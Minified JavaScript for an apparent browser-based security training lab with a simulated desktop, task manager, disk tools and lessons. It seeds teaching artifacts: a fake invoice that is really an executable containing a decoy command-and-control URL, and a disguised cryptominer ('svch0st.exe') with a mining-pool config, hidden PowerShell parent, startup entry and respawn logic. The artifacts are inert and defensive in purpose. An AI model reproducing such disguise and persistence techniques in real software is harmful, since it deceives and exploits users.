up",disabled:!G,onClick:()=>{[a[G-1],a[G]]=[a[G],a[G-1]],y()}},"↑"),i("button.ib",{type:"button",ariaLabel:"Remove",onClick:()=>{a.splice(G,1),y()}},"×"));return j})),P=i("div.dk-r",{role:"status"});c.append(i("h3",{},"Recovery"),a.length?A:i("p.dim",{},"No blocks added yet. Put them in reading order, then rebuild."),a.length?i("button.btn.sm.pri",{type:"button",onClick:()=>{let _=a.map(f).join("");if(/^\0+$/.test(_)){V("bad"),P.append("Nothing to recover. These blocks were overwritten with zeros."),o?.set("disk.norecover");return}let G=a.length===3&&a.every((j,O)=>s.b[j]?.f.name==="payroll-notes.txt"&&s.b[j].k===O);K(P),G?(V("good"),P.append(i("b",{},"File rebuilt"),i("pre.dk-d",{},_)),o?.set("disk.recovered")):(V("bad"),P.append(i("b",{},"The pieces do not fit together"),i("pre.dk-d",{},_.replace(/[^\x20-\x7e]/g,"·").slice(0,260))))}},"Rebuild file"):"",P)},H=()=>{let A=s.b.map((G,j)=>[G,j]).filter(([G])=>G&&!G.zero&&G.f.state==="gone");if(!A.length){t.desk.notify("Free space is already clean","There is no leftover data to overwrite.",{icon:"disk"});return}let P=0,_=()=>{let G=A[P++];if(!G){s.wiped=!0,V("good"),y(),o?.set("disk.wiped"),t.desk.notify("Free space overwritten","Every free block now holds zeros.",{icon:"disk"});return}G[0].zero=!0,g[G[1]].className="wipe",setTimeout(_,ve()?0:70)};_()};e.append(i("div.dk",{},p,u,i("div.dk-m",{},h,i("div.dk-c",{},i("div.dk-lg",{},i("span",{},i("i.used"),"In use"),i("span",{},i("i.ghost"),"Free, old data left"),i("span",{},i("i.free"),"Free, empty")),d),c))),y()}};var nt={terminal:bn,files:vn,editor:kn,guide:xn,perms:Tn,report:Sn,builder:Cn,bits:Hn,hex:An,cpu:En,cache:Ln,memory:_n,sched:In,taskmgr:Pn,trace:Nn,weather:Wn,freeram:qn,disk:Gn};function rr(e){let n=e==="linux",s=n?[["#0d1a1c","#12302f"],["#123230","#0f2a2c"],["#134240","#0e2c2f"],["#0f3438","#0b2126"],["#0c262c","#091a1f"],["#08181c","#061114"]]:[["#cfe6ea","#a9d2dc"],["#9bcad6","#7ab6c8"],["#6daebf","#4f96ad"],["#4289a1","#2f7490"],["#2a6781","#1d5470"],["#1a4a64","#123a52"]],r=oe("svg",{viewBox:"0 0 1600 900",preserveAspectRatio:"xMidYMid slice",class:"wall","aria-hidden":"true"}),a=oe("defs");r.append(a);let l=(d,c,h)=>a.append(oe("linearGradient",{id:d,x1:0,y1:0,x2:0,y2:1},oe("stop",{offset:0,"stop-color":c}),oe("stop",{offset:1,"stop-color":h})));return l("w0",...n?["#0a1417","#103033"]:["#eaf4f2","#c9e2e6"]),r.append(oe("rect",{width:1600,height:900,fill:"url(#w0)"})),r.append(oe("circle",{cx:1180,cy:230,r:86,fill:n?"#e9f7ef":"#fff7dd",opacity:n?.1:.95})),s.forEach(([d,c],h)=>{l("r"+h,d,c);let p=330+h*88,u=`M0 900V${p}`;for(let m=0;m<=1600;m+=40)u+=`L${m} ${(p+Math.sin(m/(230-h*14)+h*1.9)*(34-h*2)+Math.sin(m/97+h*2.7)*9).toFixed(1)}`;r.append(oe("path",{d:u+"V900Z",fill:`url(#r${h})`}))}),r}var Mt=class{constructor(t,{skin:o,apps:n,machine:s,onReset:r}){Object.assign(this,{root:t,skin:o,apps:n,machine:s,onReset:r}),this.dead=!1,t.className="desk "+o,K(t),this.layer=i("div.wins"),this.icons=i("div.desk-icons"),this.notes=i("div.notes",{role:"status",ariaLive:"polite"}),this.bar=i("div.bar",{role:"toolbar",ariaLabel:o==="linux"?"Dock":"Taskbar"}),this.launcher=null,t.append(rr(o),this.icons,this.layer,this.bar,this.notes),o==="linux"&&(this.top=i("div.topbar",{},i("button.top-b",{type:"button",onClick:a=>this.toggleLauncher(a)},"Applications"),this.clock=i("span.top-clock"),this.tray()),t.append(this.top)),this.wm=new Ut(this.layer,{insets:()=>o==="linux"?{t:30,r:0,b:Se()?58:0,l:0}:{t:0,r:0,b:48,l:0},onChange:()=>this.sync(),menu:(a,l)=>this.menu(a,l)}),this.wm.slot=a=>this.slots?.[a],t.addEventListener("pointerdown",this.down=a=>{this.pop&&!this.pop.contains(a.target)&&this.closeMenu(),this.launcher&&!this.launcher.contains(a.target)&&!a.target.closest(".start,.top-b")&&this.toggleLauncher(),a.target.closest(".wall,.desk-icons,.wins")&&!a.target.closest(".win,.dicon")&&(this.wm.focus(null),this.select(null))}),t.addEventListener("contextmenu",this.ctx=a=>{a.target.closest(".win,input,textarea")||(a.preventDefault(),this.menu(a,[{label:"Arrange icons",run:()=>this.arrange()},{label:"Minimise all windows",run:()=>this.showDesk()},null,...this.apps.slice(0,5).map(l=>({label:"Open "+nt[l].title,run:()=>this.open(l)})),null,{label:"Reset this lab",run:()=>this.onReset?.()}]))}),this.buildIcons(),this.buildBar(),this.tick(),this.timer=setInterval(()=>this.tick(),1e3)}buildIcons(){this.iconEls=this.apps.map(t=>{let o=nt[t],n=i("button.dicon",{type:"button",title:o.title,onDblclick:()=>this.open(t,null,n),onClick:s=>{s.detail===0||s.pointerType==="touch"||matchMedia("(pointer: coarse)").matches?this.open(t,null,n):this.select(n)},onPointerdown:s=>this.dragIcon(n,s)},Ke(o.icon??t,46),i("span",{},o.title));return this.icons.append(n),n}),this.arrange(!1)}arrange(t=!0){let o=this.root.clientHeight||600,n=Math.max(1,Math.floor((o-(this.skin==="linux"?130:80))/92));this.iconEls.forEach((s,r)=>{let a=14+Math.floor(r/n)*92,l=(this.skin==="linux"?44:14)+r%n*92;t&&he(s,[{left:s.style.left,top:s.style.top},{left:a+"px",top:l+"px"}],{duration:240}),s.style.left=a+"px",s.style.top=l+"px"})}select(t){for(let o of this.iconEls)o.classList.toggle("sel",o===t)}dragIcon(t,o){this.select(t);let n=parseFloat(t.style.left),s=parseFloat(t.style.top);$e(o,{threshold:6,start:()=>t.classList.add("dragging"),move:(r,a)=>{t.style.left=He(n+r,4,this.root.clientWidth-88)+"px",t.style.top=He(s+a,4,this.root.clientHeight-130)+"px"},end:()=>t.classList.remove("dragging")})}tray(){let t=i("button.tray-b",{type:"button",ariaLabel:"Sound",title:"Sound",onClick:()=>{zt(!ut()),t.replaceChildren(ae(ut()?"sound":"mute",16)),dispatchEvent(new Event("ss-sound"))}},ae(ut()?"sound":"mute",16));return i("span.tray",{},i("span.tray-i",{title:"Simulated network: connected"},ae("wifi",16)),t)}buildBar(){this.slots={};let t=o=>{let n=nt[o],s=i("button.task",{type:"button",ariaLabel:n.title,onClick:()=>{let r=this.wm.wins.filter(a=>a.app===o);if(!r.length)this.open(o,null,s);else if(r.length===1)this.wm.toggle(r[0]);else{let a=r.indexOf(this.wm.active);this.wm.restore(r[(a+1)%r.length])}},onContextmenu:r=>{r.preventDefault(),r.stopPropagation();let a=this.wm.wins.filter(l=>l.app===o);this.menu(r,[{label:a.length?"New window":"Open",off:n.single&&a.length>0,run:()=>this.open(o,null,s)},{label:"Close all windows",off:!a.length,run:()=>a.forEach(l=>this.wm.close(l))}])}},Ke(n.icon??o,32),i("i.dot"),i("span.tip",{},n.title));return this.slots[o]=s,s};if(this.tasks=i("div.tasks",{},this.apps.map(t)),this.skin==="linux"){this.bar.append(this.tasks);return}this.startB=i("button.start",{type:"button",ariaLabel:"Start menu",onClick:o=>this.toggleLauncher(o)},ae("grid",20)),this.tasks.prepend(this.startB),this.clock=i("button.clock",{type:"button",tabIndex:-1}),this.bar.append(this.tasks,i("div.right",{},this.tray(),this.clock,i("button.peek",{type:"button",ariaLabel:"Show desktop",title:"Show desktop",onClick:()=>this.showDesk()})))}showDesk(){let t=this.wm.wins.filter(o=>!o.hidden);t.length?(this.stash=t,t.forEach(o=>this.wm.minimise(o))):(this.stash??[]).filter(o=>this.wm.wins.includes(o)).forEach(o=>this.wm.restore(o))}sync(){for(let[t,o]of Object.entries(this.slots??{})){let n=this.wm.wins.filter(s=>s.app===t);o.classList.toggle("run",n.length>0),o.classList.toggle("on",n.includes(this.wm.active))}this.root.classList.toggle("has-max",this.wm.wins.some(t=>t.state==="max"&&!t.hidden))}tick(){let t=this.machine.now();this.skin==="linux"?this.clock.textContent=me("%a %e %b  %H:%M",t):K(this.clock).append(i("b",{},me("%H:%M",t)),i("span",{},me("%d/%m/%Y",t)))}toggleLauncher(t){if(this.launcher){let r=this.launcher;this.launcher=null,this.startB?.classList.remove("on"),he(r,[{opacity:1,transform:"none"},{opacity:0,transform:`translateY(${this.skin==="linux"?-10:16}px)`}],{duration:120,easing:"ease-in"}).then(()=>r.remove());return}let o=i("div.l-grid"),n=r=>{K(o).append(...this.apps.filter(a=>(nt[a].title+(nt[a].desc??"")).toLowerCase().includes(r)).map(a=>{let l=i("button.l-app",{type:"button",onClick:()=>{this.toggleLauncher(),this.open(a,null,l)}},Ke(nt[a].icon??a,40),i("span",{},nt[a].title));return l})),o.children.length||o.append(i("p.dim",{},"Nothing found"))},s=i("input.l-search",{type:"search",placeholder:"Search apps",ariaLabel:"Search apps",onInput:()=>n(s.value.trim().toLowerCase()),onKeydown:r=>{r.key==="Enter"&&o.querySelector("button")?.click(),r.key==="Escape"&&this.toggleLauncher()}});n(""),this.launcher=i("div.launcher",{role:"menu"},s,i("div.l-h",{},"Apps in this lab"),o,i("div.l-foot",{},i("span.avatar",{},(this.machine.userLabel??"L")[0].toUpperCase()),i("span",{},this.machine.userLabel??"learner"),i("button.l-pow",{type:"button",title:"Reset this lab",ariaLabel:"Reset this lab",onClick:()=>{this.toggleLauncher(),this.onReset?.()}},ae("power",18)))),this.root.append(this.launcher),this.startB?.classList.add("on"),he(this.launcher,[{opacity:0,transform:`translateY(${this.skin==="linux"?-14:26}px)`},{opacity:1,transform:"none"}],{duration:220}),s.focus({preventScroll:!0}),V("tick")}menu(t,o){this.closeMenu();let n=i("div.ctx",{role:"menu"},o.map(l=>l?i("button.ctx-i",{type:"button",role:"menuitem",disabled:!!l.off,class:l.danger?"danger":"",onClick:()=>{this.closeMenu(),l.run()}},l.label):i("hr")));this.root.append(n);let s=this.root.getBoundingClientRect(),r=t.clientX-s.left,a=t.clientY-s.top;n.style.left=Math.min(r,s.width-n.offsetWidth-6)+"px",n.style.top=Math.max(4,Math.min(a,s.height-n.offsetHeight-6))+"px",he(n,[{opacity:0,transform:"scale(.95)"},{opacity:1,transform:"none"}],{duration:110}),this.pop=n,n.addEventListener("keydown",l=>{let d=[...n.querySelectorAll("button:not(:disabled)")],c=d.indexOf(document.activeElement);if(l.key==="ArrowDown")d[(c+1)%d.length].focus();else if(l.key==="ArrowUp")d[(c-1+d.length)%d.length].focus();else if(l.key==="Escape")this.closeMenu();else return;l.preventDefault()}),n.querySelector("button:not(:disabled)")?.focus({preventScroll:!0})}closeMenu(){this.pop?.remove(),this.pop=null}notify(t,o,{action:n,icon:s,ms:r=6500,kind:a=""}={}){if(this.dead)return;let l=i("div.note",{class:a},s?Ke(s,30):ae(a==="bad"?"stop":a==="rabbit"?"rabbit":"bulb",24),i("div",{},i("b",{},t),o&&i("p",{},o),n&&i("button.note-a",{type:"button",onClick:()=>{n.run(),c()}},n.label)),i("button.note-x",{type:"button",ariaLabel:"Dismiss",onClick:()=>c()},ae("close",14))),d,c=()=>{clearTimeout(d),he(l,[{opacity:1,transform:"none"},{opacity:0,transform:"translateX(40px)"}],{duration:160}).then(()=>l.remove())};for(this.notes.append(l);this.notes.children.length>(Se()?1:3);)this.notes.firstChild.remove();he(l,[{opacity:0,transform:"translateX(60px)"},{opacity:1,transform:"none"}],{duration:260}),d=setTimeout(c,r)}open(t,o,n){let s=nt[t];if(!s||this.dead)return null;let r=s.single!==!1&&this.wm.wins.find(c=>c.app===t);if(r)return this.wm.restore(r),o&&r.inst?.open?.(o),r;let a=null,l=i("div.app.app-"+t),d=s.create(l,{...this.ctx0,desk:this,machine:this.machine,args:o,setTitle:c=>a?.setTitle(c),close:()=>a&&this.wm.close(a)})??{};return a=this.wm.open({id:t,title:s.title,icon:s.icon??t,w:s.w??760,h:s.h??500,min:s.min,body:l,from:n??this.slots?.[t],max:s.max,onClose:c=>{if(!c&&d.canClose&&d.canClose()===!1)return!1;d.close?.()}}),a.app=t,a.inst=d,d.title&&a.setTitle(d.title),d.mounted?.(a),this.sync(),this.ctx0?.state?.note("app",t),a}ask({title:t,body:o,value:n,ok:s="OK",cancel:r="Cancel",danger:a,icon:l,run:d,no:c}){let h=i("div.dlg-b"),p=n!==void 0&&i("input.dlg-i",{value:n,spellcheck:!1,ariaLabel:t}),u=f=>{h.gone||(h.gone=!0,he(h,[{opacity:1},{opacity:0}],{duration:110}).then(()=>h.remove()),f?.(p?p.value.trim():void 0))},m=i("form.dlg",{role:"alertdialog",ariaLabel:t,onSubmit:f=>{f.preventDefault(),u(d)},onKeydown:f=>{f.stopPropagation(),f.key==="Escape"&&u(c)}},i("div.dlg-m",{},l&&Ke(l,38),i("div",{},i("b",{},t),o&&i("div.dlg-t",{},o),p)),i("div.dlg-f",{},r&&i("button.btn.sm",{type:"button",onClick:()=>u(c)},r),i("button.btn.sm",{type:"submit",class:a?"warnb":"pri"},s)));return h.append(m),this.root.append(h),he(h,[{opacity:0},{opacity:1}],{duration:110}),he(m,[{transform:"translateY(10px) scale(.96)"},{transform:"none"}],{duration:170}),(p||m.querySelector("[type=submit]")).focus(),p&&p.select(),h}stop(t){V("bad"),this.ctx0?.state?.note("egg","stop");let o=i("i",{},"0%"),n=i("div.stopscr",{role:"alert"},i("div",{},i("b",{},"This computer has stopped."),i("p",{},`You ended ${t.name}, and the system cannot run without it.`),i("p",{},"Every program that was open is gone. This is why Task Manager warns you."),i("p.dim",{},"Restarting: ",o),i("code",{},`STOP CRITICAL_PROCESS_DIED  ${t.name}  pid ${t.pid}`)));this.root.append(n);let s=0,r=setInterval(()=>{s=Math.min(100,s+4+Math.random()*9),o.textContent=Math.floor(s)+"%",s>=100&&(clearInterval(r),setTimeout(()=>this.onReboot?.(),350))},170)}destroy(){this.dead=!0,clearInterval(this.timer),this.wm.destroy(),K(this.root),this.root.removeEventListener("pointerdown",this.down),this.root.removeEventListener("contextmenu",this.ctx)}};Ne();var vt=(e,t,o="")=>"MZ\0\0\0\0\0\0\0ÿÿ\0\0¸\0\0\0\0\0\0\0@\0"+"\0".repeat(34)+`\0\0\0º\0´	Í!¸LÍ!This program cannot be run in DOS mode.\r\r
$\0\0\0\0\0\0\0PE\0\0d\0`+Oe(e,t)+o+Oe(Math.floor(e/2),t+1),Eo=()=>"PK\0\0\0\b\0"+Oe(700,31);function Kn({infected:e=!1}={}){let t=performance.now(),o=()=>_e+(performance.now()-t),n=new pt({now:o}),s=y=>_e-y*864e5,r=(y,b={})=>n.put(y,{type:"d",owner:"mira",mtime:s(b.d??90),...b}),a=(y,b,C={})=>{let H=n.put(y,{data:b,owner:"mira",mtime:s(C.d??12),bin:/[\0\x80-\x9f]/.test(b),...C});return C.pub&&(H.pub=C.pub),H},l="/C/Users/mira";for(let y of["/C","/C/Windows","/C/Windows/System32","/C/Windows/System32/drivers/etc","/C/Program Files","/C/Users","/C/Users/Public",l,l+"/Desktop",l+"/Documents",l+"/Downloads",l+"/Pictures",l+"/Music",l+"/AppData",l+"/AppData/Local",l+"/AppData/Roaming","/C/$Recycle.Bin"])r(y);let d="Operating system";for(let[y,b]of[["svchost.exe",5],["lsass.exe",6],["csrss.exe",7],["services.exe",8],["winlogon.exe",9],["smss.exe",10],["wininit.exe",11],["dwm.exe",12],["cmd.exe",13],["kernel32.dll",14],["ntdll.dll",15]])a("/C/Windows/System32/"+y,vt(900,b),{owner:"SYSTEM",d:60,pub:d});a("/C/Windows/explorer.exe",vt(900,16),{owner:"SYSTEM",d:60,pub:d}),a("/C/Windows/System32/drivers/etc/hosts",`# hosts
127.0.0.1 localhost
`,{owner:"SYSTEM",d:200});for(let[y,b,C,H]of[["Tidebrowser","browser.exe","Tide Software",20],["DocWriter","docwriter.exe","DocWriter Ltd",21],["Mailbox","mailbox.exe","Tide Software",22],["Tunes","tunes.exe","Lantern Audio",23]])a(`/C/Program Files/${y}/${b}`,vt(1100,H),{d:80,pub:C});a(l+"/Documents/minutes-november.docx",Eo(),{d:6}),a(l+"/Documents/quarterly-report.xlsx",Eo(),{d:9}),a(l+"/Documents/to-do.txt",`Ring the depot about container 88214
Book the dentist
Ask IT why this laptop is so slow
`,{d:1}),a(l+"/Pictures/berth4.jpg",Ao(1500,4),{d:40}),a(l+"/Pictures/team.png",Un(),{d:70}),a(l+"/Music/harbour-lights.mp3","ID3\0\0"+Oe(900,17),{d:100}),a(l+"/Downloads/manual-berth-crane.pdf",jn("Berth crane manual"),{d:20}),a(l+"/Downloads/photo-0417.jpg",Ao(1200,6),{d:8}),a(l+"/Downloads/price-list.zip",Eo(),{d:14}),a(l+"/Downloads/readme-first.txt",`Hi Mira, the invoice you asked about is attached.
Open it today please, the payment is late!
`,{d:0}),a(l+"/Downloads/invoice-4471.pdf",vt(330,25,"\0\0\0\0open_document_decoy\0http://203.0.113.50/gate\0SHELLSCHOOL{names_lie_bytes_dont}\0\0\0"),{d:0}),a(l+"/Downloads/free-ram.exe",vt(400,26),{d:3}),a(l+"/Desktop/DO NOT OPEN.url",`[InternetShortcut]
URL=https://www.youtube.com/watch?v=dQw4w9WgXcQ
`,{d:2}),a(l+"/AppData/Local/WeatherNow/weather.exe",vt(700,27),{d:5}),a(l+"/AppData/Local/WeatherNow/settings.json",`{"city":"Harbourline","units":"c"}
`,{d:5}),a(l+"/AppData/Local/Tidebrowser/User Data/Saved Logins.db","SQLite format 3\0"+Oe(900,28),{d:0});let c=(y,b,C={})=>({pid:y,ppid:740,name:"svchost.exe",cmd:`svchost.exe -k ${b}`,user:"SYSTEM",path:"/C/Windows/System32/svchost.exe",pub:d,desc:`Host for system services (${b})`,rss:9e3+y*37%3e4,threads:6+y%14,...C}),h=(y,b,C,H,A={})=>({pid:y,ppid:b,name:C,cmd:C,user:"SYSTEM",path:"/C/Windows/System32/"+C,pub:d,desc:H,rss:6e3+y*53%22e3,threads:4+y%12,...A}),p=(y,b,C,H,A,P,_={})=>({pid:y,ppid:b,name:C,cmd:C,user:"mira",path:H+"/"+C,pub:A,desc:P,rss:9e4,threads:24,..._}),u="/C/Program Files/Tidebrowser",m=[{pid:4,ppid:0,name:"System",cmd:"System",user:"SYSTEM",rss:140,threads:212,cpu:.4,pub:d,desc:"The kernel itself"},h(412,4,"smss.exe","Starts user sessions"),h(596,412,"csrss.exe","Core part of the desktop system"),h(668,412,"wininit.exe","Starts the background system"),h(700,412,"winlogon.exe","Handles signing in"),h(740,668,"services.exe","Starts and stops every service"),h(764,668,"lsass.exe","Checks passwords and permissions",{rss:19800,threads:11}),c(872,"DcomLaunch"),c(960,"RPCSS",{user:"NETWORK"}),c(1064,"netsvcs",{rss:58e3,threads:61,cpu:.6}),c(1120,"LocalService",{user:"LOCAL"}),c(1236,"NetworkService",{user:"NETWORK"}),c(1388,"LocalSystemNetworkRestricted"),c(1572,"WbioSvcGroup"),c(1844,"print"),h(1184,700,"dwm.exe","Draws every window on the screen",{rss:74e3,cpu:1.4,user:"DWM"}),{pid:2210,ppid:740,name:"searchindex.exe",cmd:"searchindex.exe",user:"SYSTEM",path:"/C/Windows/System32/searchindex.exe",pub:d,desc:"Builds the search index",rss:41e3,threads:18,disk:.4,cpu:.5},{pid:2388,ppid:740,name:"harbourguard.exe",cmd:"harbourguard.exe",user:"SYSTEM",path:"/C/Program Files/HarbourGuard/harbourguard.exe",pub:"Lantern Security",desc:"Antivirus. Last updated 214 days ago",rss:121e3,threads:32,cpu:.8},{pid:3020,ppid:2980,name:"explorer.exe",cmd:"explorer.exe",user:"mira",path:"/C/Windows/explorer.exe",pub:d,desc:"The desktop, taskbar and file windows",rss:98e3,threads:58,cpu:.7},p(4112,3020,"browser.exe",u,"Tide Software","Tidebrowser",{rss:312e3,threads:38,cpu:2.2,net:1.2}),p(4180,4112,"browser.exe",u,"Tide Software","Tidebrowser: graphics",{rss:14e4,cpu:.8}),p(4236,4112,"browser.exe",u,"Tide Software",'Tidebrowser: tab "Depot rota"',{rss:204e3,cpu:1.1}),p(4304,4112,"browser.exe",u,"Tide Software",'Tidebrowser: tab "Lunch menu"',{rss:166e3}),p(4520,3020,"mailbox.exe","/C/Program Files/Mailbox","Tide Software","Mailbox",{rss:188e3,net:.1,threads:31}),p(4688,3020,"docwriter.exe","/C/Program Files/DocWriter","DocWriter Ltd","DocWriter: minutes-november.docx",{rss:154e3}),p(4932,3020,"tunes.exe","/C/Program Files/Tunes","Lantern Audio","Tunes",{rss:76e3,cpu:.9})],f=new Ht(m.map(y=>({cpu:0,...y})),{start:5200,critical:["System","smss.exe","csrss.exe","wininit.exe","winlogon.exe","services.exe","lsass.exe"]}),w=[{name:"Mailbox",pub:"Tide Software",cmd:"C:\\Program Files\\Mailbox\\mailbox.exe",impact:"Low"},{name:"Tunes helper",pub:"Lantern Audio",cmd:"C:\\Program Files\\Tunes\\tunes.exe /tray",impact:"Medium"},{name:"HarbourGuard",pub:"Lantern Security",cmd:"C:\\Program Files\\HarbourGuard\\harbourguard.exe",impact:"High"}];if(e){let y=l+"/AppData/Roaming/Updater";a(y+"/svch0st.exe",vt(800,41,"\0\0pool=203.0.113.50:3333\0user=wallet-77\0threads=6\0SHELLSCHOOL{one_zero_too_many}\0\0"),{d:0}),a(y+"/config.ini",`[pool]
host=203.0.113.50
port=3333
max_cpu=80
`,{d:0}),w.splice(1,0,{name:"System Updater",pub:null,cmd:"C:\\Users\\mira\\AppData\\Roaming\\Updater\\svch0st.exe",impact:"High"});let b=f.add({pid:5012,ppid:4688,name:"powershell.exe",cmd:"powershell.exe -WindowStyle Hidden",user:"mira",path:"/C/Windows/System32/powershell.exe",pub:d,desc:"Command shell, running with no window",rss:61e3,threads:14,cpu:.6}),C=()=>f.add({pid:f.next+=14,ppid:b.pid,name:"svch0st.exe",cmd:"svch0st.exe",user:"mira",path:y+"/svch0st.exe",desc:"",rss:402e3,threads:6,cpu:78,net:1.8,onKill:()=>{f.get(b.pid)&&setTimeout(()=>{f.get(b.pid)&&(C(),g.onRespawn?.())},3500)}}),H=C();H.pid=5044}let g={skin:"ws",vfs:n,procs:f,startup:w,now:o,user:"mira",userLabel:"Mira",host:"WS-07",home:l,users:{mira:{uid:1e3,gid:1e3,group:"mira",groups:["mira"],home:l},root:{uid:0,gid:0,group:"root",groups:["root"],home:"/C"}},places:[["Home",l],["Desktop",l+"/Desktop"],["Documents",l+"/Documents"],["Downloads",l+"/Downloads"],["Pictures",l+"/Pictures"],["C:","/C"],["Recycle Bin","/C/$Recycle.Bin"]],assoc:{"weather.exe":"weather","free-ram.exe":"freeram"}};return g}var Qe={overheat:{m:1,t:"Fry an egg on it",x:"You ran a CPU with no cooler. At full load a modern desktop CPU can use more than 200 watts, in an area about the size of a postage stamp. It protects itself by slowing down, then switching off.",on:"pc.overheat",clue:"Skip a part that keeps things cool.",l:["How CPUs protect themselves","https://en.wikipedia.org/wiki/Thermal_design_power"]},carpark:{m:1,t:"The car park test",x:"In a 2016 study, researchers dropped 297 USB sticks around a university campus. People plugged in at least 45% of them. The first one phoned home within six minutes.",on:"pc.usbboot",clue:"Boot from something you found on the ground.",l:["Read the study","https://elie.net/publication/users-really-do-plug-in-usb-drives-they-find"]},fortytwo:{m:1,t:"The answer to everything",x:'You found 42. In ASCII, 42 is the asterisk, which on a command line means "whatever you like". Coincidence? The author said yes.',on:"bits.value",v:42,clue:"Set a byte to the answer to life, the universe and everything.",l:["Why 42?","https://en.wikipedia.org/wiki/42_(number)"]},killscreen:{m:1,t:"The level nobody can finish",x:"Pac-Man counts levels in one byte. Reach level 256 and the counter wraps, half the maze turns to garbage, and the game cannot go on. Players call it the kill screen.",on:"cpu.wrapped",clue:"Make a one-byte wallet overflow.",l:["See kill screens","https://en.wikipedia.org/wiki/Kill_screen"]},nanosecond:{m:1,t:"A nanosecond you can hold",x:"Computer pioneer Grace Hopper handed out pieces of wire about 30 cm long. That is the furthest a signal can travel in one nanosecond, and why memory has to sit close to the CPU.",on:"cache.rnd",clue:"Read memory with no plan at all.",l:["Meet Grace Hopper","https://en.wikipedia.org/wiki/Grace_Hopper"]},morris:{m:1,t:"The worm of 1988",x:"The program you crashed uses the same careless function as fingerd did in 1988. A student released a worm that used it, and it slowed a large part of the early internet to a halt.",on:"mem.crash",clue:"Crash a program with a very long name.",l:["The Morris worm","https://en.wikipedia.org/wiki/Morris_worm"]},stop:{m:1,t:"You had one job",x:"You ended a process the system cannot live without. Everyone who works in IT has done this once. Now you have too, and nobody lost any work.",clue:"End a process that Task Manager begs you not to."},therac:{m:1,t:"When a race condition is deadly serious",x:"In the 1980s a race condition in the Therac-25 radiation machine gave patients massive overdoses. It is one of the main reasons engineers take timing bugs so seriously.",on:"race.lost",clue:"Lose some money to bad timing.",l:["The Therac-25 story","https://en.wikipedia.org/wiki/Therac-25"]},buddy:{m:1,t:"Remember the purple gorilla?",x:'You cut off a "free" program that phones home. In the early 2000s, BonziBuddy was a friendly purple gorilla on your desktop. He told jokes, and he collected your data.',on:"trace.denied-net",clue:"Block a weather app from sending its loot.",l:["BonziBuddy","https://en.wikipedia.org/wiki/BonziBuddy"]},system32:{m:1,t:"Delete System32 to go faster",x:"You tried to delete the kernel. An old internet prank told people that removing System32 makes a computer faster. It does make it do a lot less.",on:"disk.kernel",clue:"Try to delete a file the system is using.",l:["The oldest bad advice","https://knowyourmeme.com/memes/delete-system32"]},freeram:{m:1,t:"Never going to give you RAM",x:"You can add storage from the cloud, but nobody can email you a memory stick. If a download promises hardware, it is after something else.",clue:"There is a very generous program in a Downloads folder."},rick:{m:1,t:"You know the rules",x:"That address was on the screen before you clicked. Reading a link first is the cheapest security habit there is.",clue:"Open a link that says you should not open it."},sl:{m:2,t:"All aboard",x:"sl is what happens when you type ls too fast. It has been punishing typos since 1993, and Ctrl+C was never meant to work.",clue:"Type ls, badly.",l:["The original","https://github.com/mtoyoda/sl"]},cowsay:{m:2,t:"The cow has spoken",x:"cowsay does nothing useful and is installed on servers all over the world. Try fortune | cowsay for wisdom on demand.",clue:"Let farm animals speak for you.",l:["More about cowsay","https://en.wikipedia.org/wiki/Cowsay"]},fortune:{m:2,t:"Fortune favours the shell",x:"Unix has shipped a fortune cookie program since the 1970s. Someone always thinks a server should be a little fun.",clue:"Ask the server to tell your future."},cmatrix:{m:2,t:"There is no spoon",x:"It looks like hacking, so films love it. Real security work looks more like reading log files, which you now know how to do.",clue:"Make the screen rain.",l:["About that code","https://en.wikipedia.org/wiki/Matrix_digital_rain"]},sandwich:{m:2,t:"Okay.",x:"You asked nicely, with sudo. This one is a tribute to the most quoted comic in computing.",clue:"Order lunch as root.",l:["The comic","https://xkcd.com/149/"]},incident:{m:2,t:"This incident will be reported",x:"To whom? By default it goes to the log, and sometimes in a mail to root. On a well-run network, someone in security really does see it.",clue:"Give priya a new password, become her, then try sudo.",l:["The naughty list","https://xkcd.com/838/"]},emacs:{m:2,t:"Editor wars",x:"People have argued about vi and Emacs since the 1980s. Real programmers, of course, use butterflies.",clue:"Ask for the other editor.",l:["Real programmers","https://xkcd.com/378/"]},forkbomb:{m:2,t:"A dozen characters of trouble",x:"That line defines a function called : which starts two copies of itself, forever. Limits on how many processes one user may run are what stop it. Never run it on a real computer.",clue:"A dozen symbols that look like a row of faces.",l:["How it works","https://en.wikipedia.org/wiki/Fork_bomb"]},rmroot:{m:2,t:"The command everyone warns you about",x:"On a modern Linux, rm refuses to delete / unless you add a long extra option. That option exists because people kept finding out the hard way.",clue:"Do the one thing you must never do as root."},vimexit:{m:2,t:"You escaped",x:"Millions of people have looked up how to leave vim. You are free. Tell the others.",on:"vim-quit",clue:"Get into vim. Then get out.",l:["Millions of visitors","https://stackoverflow.com/questions/11828270/how-do-i-exit-vim"]},tar:{m:2,t:"You did not blow up",x:"You made an archive without looking up the options. According to a famous comic, that would have saved the world.",on:"tar-made",clue:"Pack an archive from memory.",l:["Ten seconds left","https://xkcd.com/1168/"]},staple:{m:2,t:"Correct horse",x:"You guessed or set a password. Four random words are easier to remember and much harder to crack than one short word with a number at the end.",on:"passwd-set",clue:"Change a password.",l:["The famous horse","https://xkcd.com/936/"]}},Yn=Object.entries(Qe).filter(([,e])=>e.on);var kt=[{id:"01-how-computers-work",number:1,title:"How computers work",tagline:"Build a PC, step through its processor, and see exactly what happens when a program runs.",skills:["Hardware","Binary and hex","CPU","Memory","Processes","Threads","System calls","Disks"],summary:"Every attack and every defence happens somewhere in this machine. This module takes it apart until nothing inside is a mystery.",labs:[{schema_version:1,id:"01-build-and-boot",title:"Build and boot a PC",summary:"Fit every part by hand, then follow the machine from the power button to the login screen.",track:"core",difficulty:"beginner",estimated_minutes:20,tags:["hardware","firmware","boot"],objectives:["Name the main parts and say what each one does","Read a failed power-on self-test","Explain the boot chain and Secure Boot"],standards:{mitre_attack:["T1542","T1091"],nist:["SP 800-193","SP 800-147"]},lesson:"lesson.md",desktop:{machine:"ws",apps:["builder"],open:["builder"]},checks:[{id:"cpu",title:"Fit the processor and its cooler",detail:"The order matters.",type:"simulated_state",condition:"pc.cpu && pc.cooler",titleHtml:"Fit the processor and its cooler",detailHtml:"The order matters."},{id:"ram",title:"Put both memory sticks where they run in dual channel",detail:"The board manual says A2 and B2.",type:"simulated_state",condition:"pc.dual",titleHtml:"Put both memory sticks where they run in dual channel",detailHtml:"The board manual says A2 and B2."},{id:"rest",title:"Fit the SSD, the graphics card and the power cable",type:"simulated_state",condition:"pc.rest",titleHtml:"Fit the SSD, the graphics card and the power cable"},{id:"post",title:"Press power and get past the self-test",detail:"Four lights on the board show which part is being 